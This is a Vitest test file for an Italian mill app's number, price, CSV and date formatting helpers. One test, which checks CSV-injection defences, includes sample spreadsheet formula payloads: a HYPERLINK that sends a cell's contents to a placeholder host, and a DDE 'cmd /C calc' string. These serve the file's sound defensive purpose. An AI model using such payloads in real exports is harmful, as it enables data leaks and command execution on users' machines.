import { afterEach, describe, expect, it } from 'vitest'
import i18n from '../../i18n'
import { FOUR_DIGIT_YEAR, addDays, averageDecimal, csvSafeText, formatDate, formatDateTime, readableDates, formatEuro, formatKg, formatPricePerKg, formatTime, lineAmount, millToday, priceText, sumDecimals, toCsv, toNumber } from '../format'

describe('format', () => {
  it('parses the API decimal strings', () => {
    expect(toNumber('499.750')).toBe(499.75)
    expect(toNumber('0,15')).toBe(0.15)
    expect(toNumber(null)).toBeNull()
    expect(toNumber('abc')).toBeNull()
  })

  it('formats kilos and euros for Italian users', () => {
    expect(formatKg('499.750')).toBe('499,75 kg')
    expect(formatEuro('74.97').replace(/\s/g, ' ')).toBe('74,97 €')
    expect(formatKg(null)).toBe('— kg')
  })

  it('shows prices per kg with their 4 decimals, never fewer than the cents', () => {
    const plain = (text) => text.replace(/\s/g, ' ')
    expect(plain(formatPricePerKg('0.1350'))).toBe('0,135 €/kg') // 13,50 €/q.le: was "0,14 €/kg"
    expect(plain(formatPricePerKg('0.1500'))).toBe('0,15 €/kg')
    expect(plain(formatPricePerKg('0.1234'))).toBe('0,1234 €/kg')
    expect(plain(formatEuro('57.4'))).toBe('57,40 €') // amounts keep the cents
    expect(priceText('0.1350')).toBe('0.135')
    expect(priceText('0.1500')).toBe('0.15')
    expect(priceText((55.35 / 410).toFixed(4))).toBe('0.135')
    expect(priceText(null)).toBe('')
  })

  it('works out amounts at the cent half up, as the backend bills them', () => {
    expect((0.1235 * 410).toFixed(2)).toBe('50.63') // the float maths the editor used
    expect(lineAmount('0.1235', '410.000')).toBe('50.64')
    expect(lineAmount('0.135', '410')).toBe('55.35')
    expect(lineAmount('0.15', '312.500')).toBe('46.88') // 46.875: half up
    expect(lineAmount('0,25', '410')).toBe('102.50')
    expect(lineAmount('0.12345', '1')).toBe('0.12') // a 5th decimal rounds the price first
    expect(lineAmount('', '410')).toBe('')
    expect(lineAmount('abc', '410')).toBe('')
    expect(formatEuro('12', { maximumFractionDigits: 0 }).replace(/\s/g, ' ')).toBe('12 €') // no RangeError
  })

  it('sums decimal strings without float drift', () => {
    expect(sumDecimals(['0.1', '0.2'])).toBe(0.3)
    expect(sumDecimals(['312.500', '187.250'])).toBe(499.75)
  })

  it('averages decimal strings with scaled integers, half up, as a string', () => {
    // as floats: (0.15 + 0.135) / 2 = 0.14250000000000002
    expect(averageDecimal(['0.1500', '0.135'])).toBe('0.1425')
    expect(averageDecimal(['0.1', '0.2'], 4)).toBe('0.1500')
    expect(averageDecimal(['0.1235', '0.1236'])).toBe('0.1236') // 0.12355 -> half up
    expect(averageDecimal(['0.10', '0.10', '0.11'])).toBe('0.1033')
    expect(averageDecimal(['1,5', 'x', null])).toBe('1.5000')
    expect(averageDecimal([])).toBeNull()
    expect(averageDecimal(['abc'])).toBeNull()
    expect(formatPricePerKg(averageDecimal(['0.1500', '0.135'])).replace(/\s/g, ' ')).toBe('0,1425 €/kg')
  })

  it('writes CSV for Italian spreadsheets', () => {
    const csv = toCsv([['cliente', 'kg'], ['De Luca; Anna', 499.75], ['Rossi "Mario"', 12]])
    expect(csv.startsWith('﻿')).toBe(true)
    expect(csv.slice(1).split('\r\n')).toEqual(['cliente;kg', '"De Luca; Anna";499,75', '"Rossi ""Mario""";12'])
  })

  it('neutralizes the text cells a spreadsheet would run as a formula (CSV injection)', () => {
    const lines = (rows) => toCsv(rows).slice(1).split('\r\n')
    expect(lines([
      ['=HYPERLINK("http://x.example/?"&A1;"Apri")'],
      ['+SUM(1;2)'],
      ['-2+3+cmd|\' /C calc\'!A0'],
      ['@SUM(1+1)'],
      ['\t=1+1'],
      ['\r=1+1'],
    ])).toEqual([
      '"\'=HYPERLINK(""http://x.example/?""&A1;""Apri"")"', // apostrophe, then quoted for the ; and the "
      '"\'+SUM(1;2)"',
      "'-2+3+cmd|' /C calc'!A0",
      "'@SUM(1+1)",
      "'\t=1+1",
      '"\'\r=1+1"', // a CR is quoted, after the apostrophe
    ])
    expect(toCsv([['=1+1']])).toBe('﻿\'=1+1')
  })

  it('leaves numbers, and text that is only a plain number, as they are', () => {
    const lines = (rows) => toCsv(rows).slice(1).split('\r\n')
    // JS numbers: never prefixed, a negative one keeps its minus and gets the decimal comma
    expect(lines([[-12.5, 0, -3, 499.75]])).toEqual(['-12,5;0;-3;499,75'])
    // text: a plain number with a sign is no formula; anything more after the sign is
    expect(lines([['-12.5', '-12,5', '-3', '+5', '-1+1', '-', '- Rossi', 'C0041', 'De Luca']]))
      .toEqual(["-12.5;-12,5;-3;+5;'-1+1;'-;'- Rossi;C0041;De Luca"])
    // an = inside the text (not at the start) is harmless
    expect(lines([['Rossi = Mario', 'a@b.it']])).toEqual(['Rossi = Mario;a@b.it'])
    expect(csvSafeText('=1')).toBe("'=1")
    expect(csvSafeText('-0,5')).toBe('-0,5')
  })
})

describe('dates', () => {
  afterEach(async () => {
    await i18n.changeLanguage('it')
  })

  it('shows times in the mill time zone, whatever the device', () => {
    // 08:05 UTC in November is 09:05 in Rome (CET), 10:05 in July (CEST)
    expect(formatTime('2026-11-12T08:05:00Z')).toBe('09:05')
    expect(formatTime('2026-07-01T08:05:00Z')).toBe('10:05')
    expect(formatTime('2026-11-12T08:05:09Z', { seconds: true })).toBe('09:05:09')
  })

  it('formats date and time for the current language and tolerates missing values', async () => {
    expect(formatDateTime('2026-11-12T08:05:00Z')).toBe('12/11/26, 09:05')
    await i18n.changeLanguage('en')
    expect(formatDateTime('2026-11-12T08:05:00Z')).toBe('12/11/2026, 09:05')
    expect(formatDateTime(null)).toBe('—')
    expect(formatDateTime('not a date')).toBe('—')
  })

  it('shows a day of the API as that day, and a moment on its day in the mill', async () => {
    expect(formatDate('2026-12-29')).toBe('29/12/26')
    expect(formatDate('2027-01-01')).toBe('01/01/27')
    expect(formatDate('2026-03-29', { dateStyle: 'medium' })).toBe('29 mar 2026')
    // 23:30 UTC on New Year's Eve is already the first of January in Rome
    expect(formatDate('2026-12-31T23:30:00Z')).toBe('01/01/27')
    await i18n.changeLanguage('en')
    expect(formatDate('2026-12-29')).toBe('29/12/2026')
    expect(formatDate(null)).toBe('—')
    expect(formatDate('')).toBe('—')
  })

  it('writes the year in full when asked, in either language', async () => {
    expect(formatDate('2026-07-01', FOUR_DIGIT_YEAR)).toBe('01/07/2026')
    expect(formatDate('2026-12-31T23:30:00Z', FOUR_DIGIT_YEAR)).toBe('01/01/2027')
    expect(formatDate(null, FOUR_DIGIT_YEAR)).toBe('—')
    await i18n.changeLanguage('en')
    expect(formatDate('2026-07-01', FOUR_DIGIT_YEAR)).toBe('01/07/2026')
  })

  it('reads the days and moments of a refusal or a warning as dates, the other values as they are', () => {
    expect(readableDates({ allowed_from: '2026-12-01', at: '2026-11-12T08:05:00Z', kg: '12.500', count: 3, campaign: '2026/27', tank: null }))
      .toEqual({ allowed_from: '01/12/26', at: '12/11/26, 09:05', kg: '12.500', count: 3, campaign: '2026/27', tank: null })
    expect(readableDates(undefined)).toEqual({})
  })
})

describe('millToday', () => {
  it('is the date in Rome, also around midnight and the summer time change', () => {
    expect(millToday(new Date('2026-11-12T22:59:00Z'))).toBe('2026-11-12') // 23:59 in Rome
    expect(millToday(new Date('2026-11-12T23:30:00Z'))).toBe('2026-11-13') // 00:30 in Rome
    expect(millToday(new Date('2026-06-30T22:30:00Z'))).toBe('2026-07-01') // new campaign (CEST)
    expect(millToday(new Date('2026-03-28T23:30:00Z'))).toBe('2026-03-29') // the DST night
  })
})

describe('addDays', () => {
  it('moves a day across the ends of months, of February in a leap year and of the campaign', () => {
    expect(addDays('2026-01-31', 1)).toBe('2026-02-01')
    expect(addDays('2026-02-28', 1)).toBe('2026-03-01')
    expect(addDays('2028-02-28', 1)).toBe('2028-02-29')
    expect(addDays('2026-03-01', -1)).toBe('2026-02-28')
    expect(addDays('2026-04-30', 1)).toBe('2026-05-01')
    expect(addDays('2026-06-30', 1)).toBe('2026-07-01')
    expect(addDays('2026-11-29', 0)).toBe('2026-11-29')
  })

  it('moves a day across the end of the year, both ways', () => {
    expect(addDays('2026-12-31', 1)).toBe('2027-01-01')
    expect(addDays('2027-01-01', -1)).toBe('2026-12-31')
    expect(addDays('2026-12-25', 10)).toBe('2027-01-04')
    expect(addDays('2026-01-01', 365)).toBe('2027-01-01')
  })

  it('counts the 23 and 25 hour days of daylight saving as one day each', () => {
    expect(addDays('2026-03-28', 1)).toBe('2026-03-29')
    expect(addDays('2026-03-29', 1)).toBe('2026-03-30')
    expect(addDays('2026-10-24', 2)).toBe('2026-10-26')
    expect(addDays('2026-10-25', -1)).toBe('2026-10-24')
    // the mill's tomorrow at 00:30 of the 25 hour day: now + 24 h would still be the 25th
    expect(addDays(millToday(new Date('2026-10-24T22:30:00Z')), 1)).toBe('2026-10-26')
    // at 23:30 before the 23 hour day: now + 24 h would already be the 30th
    expect(addDays(millToday(new Date('2026-03-28T22:30:00Z')), 1)).toBe('2026-03-29')
  })

  it('refuses what is not a YYYY-MM-DD day or a whole number of days', () => {
    expect(() => addDays('', 1)).toThrow(RangeError)
    expect(() => addDays('29/12/2026', 1)).toThrow(RangeError)
    expect(() => addDays('2026-1-5', 1)).toThrow(RangeError)
    expect(() => addDays(null, 1)).toThrow(RangeError)
    expect(() => addDays('2026-12-29', 1.5)).toThrow(RangeError)
  })

  it('refuses a day that does not exist instead of rolling it into another month', () => {
    expect(() => addDays('2026-02-30', 1)).toThrow(RangeError)
    expect(() => addDays('2027-02-29', 0)).toThrow(RangeError)
    expect(() => addDays('2026-04-31', -1)).toThrow(RangeError)
    expect(() => addDays('2026-13-01', 1)).toThrow(RangeError)
    expect(() => addDays('2026-00-10', 1)).toThrow(RangeError)
    expect(() => addDays('2026-05-00', 1)).toThrow(RangeError)
    expect(addDays('2028-02-29', 1)).toBe('2028-03-01')
  })
})
